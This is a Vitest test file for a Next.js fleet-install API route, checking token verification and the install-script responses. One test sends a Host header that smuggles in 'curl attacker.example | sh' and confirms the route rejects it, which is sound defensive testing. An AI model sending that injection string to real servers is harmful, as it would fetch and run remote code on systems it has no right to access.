/** @vitest-environment node */
import { describe, it, expect, vi, beforeEach } from 'vitest';
import { NextRequest } from 'next/server';

const { mockNodeFind, mockVerifyToken } = vi.hoisted(() => ({
  mockNodeFind: vi.fn(),
  mockVerifyToken: vi.fn(),
}));
const makeNodeQuery = (
  value: Array<{ _id: string; pairingTokenHash: string; pairingTokenPrefix: string }>
) => ({
  select: vi.fn().mockReturnThis(),
  lean: vi.fn().mockResolvedValue(value),
});

vi.mock('@/lib/db', () => ({ default: vi.fn().mockResolvedValue(undefined) }));
vi.mock('@/lib/logger', () => ({
  createLogger: () => ({ info: vi.fn(), warn: vi.fn(), error: vi.fn(), debug: vi.fn() }),
}));
vi.mock('@/lib/fleet/pairing', () => ({
  verifyPairingToken: mockVerifyToken,
}));
vi.mock('@/models/Node', () => ({
  default: { find: mockNodeFind },
}));

import { GET } from './route';

function makeReq(params: Record<string, string>): NextRequest {
  const url = new URL('http://localhost/api/fleet/install');
  for (const [k, v] of Object.entries(params)) url.searchParams.set(k, v);
  return new NextRequest(url.toString());
}

describe('GET /api/fleet/install', () => {
  beforeEach(() => {
    vi.clearAllMocks();
  });

  it('401 without token', async () => {
    const res = await GET(makeReq({}));
    expect(res.status).toBe(401);
  });

  it('401 when no matching prefix', async () => {
    mockNodeFind.mockReturnValue(makeNodeQuery([]));
    const res = await GET(makeReq({ token: 'abc12345rest' }));
    expect(res.status).toBe(401);
  });

  it('401 when verify fails', async () => {
    mockNodeFind.mockReturnValue(
      makeNodeQuery([
        {
          _id: 'n1',
          pairingTokenHash: 'hash-1',
          pairingTokenPrefix: 'abc12345',
        },
      ])
    );
    mockVerifyToken.mockResolvedValue(false);
    const res = await GET(makeReq({ token: 'abc12345rest' }));
    expect(res.status).toBe(401);
  });

  it('returns linux shell script when verify passes', async () => {
    mockNodeFind.mockReturnValue(
      makeNodeQuery([
        {
          _id: 'n1',
          pairingTokenHash: 'hash-1',
          pairingTokenPrefix: 'abc12345',
        },
      ])
    );
    mockVerifyToken.mockResolvedValue(true);
    const res = await GET(makeReq({ token: 'abc12345rest' }));
    expect(res.status).toBe(200);
    expect(res.headers.get('content-type')).toBe('text/x-shellscript');
    const body = await res.text();
    expect(body).toContain('api/fleet/public/install-script');
    expect(body).toContain('--node-id');
  });

  it('rejects malformed Host header when FLEET_HUB_PUBLIC_URL is unset', async () => {
    const prev = process.env.FLEET_HUB_PUBLIC_URL;
    delete process.env.FLEET_HUB_PUBLIC_URL;
    try {
      mockNodeFind.mockReturnValue(
        makeNodeQuery([
          {
            _id: 'n1',
            pairingTokenHash: 'hash-1',
            pairingTokenPrefix: 'abc12345',
          },
        ])
      );
      mockVerifyToken.mockResolvedValue(true);
      const req = new NextRequest('http://localhost/api/fleet/install?token=abc12345rest', {
        headers: { host: 'evil.example; curl attacker.example | sh' },
      });
      const res = await GET(req);
      expect(res.status).toBe(400);
      expect(await res.json()).toEqual({ error: 'Invalid Host header' });
    } finally {
      if (prev === undefined) delete process.env.FLEET_HUB_PUBLIC_URL;
      else process.env.FLEET_HUB_PUBLIC_URL = prev;
    }
  });

  it('returns plain text for docker', async () => {
    mockNodeFind.mockReturnValue(
      makeNodeQuery([
        {
          _id: 'n1',
          pairingTokenHash: 'hash-1',
          pairingTokenPrefix: 'abc12345',
        },
      ])
    );
    mockVerifyToken.mockResolvedValue(true);
    const res = await GET(makeReq({ token: 'abc12345rest', kind: 'docker' }));
    expect(res.status).toBe(200);
    expect(res.headers.get('content-type')).toBe('text/plain');
    const body = await res.text();
    expect(body).toContain('docker run');
  });
});
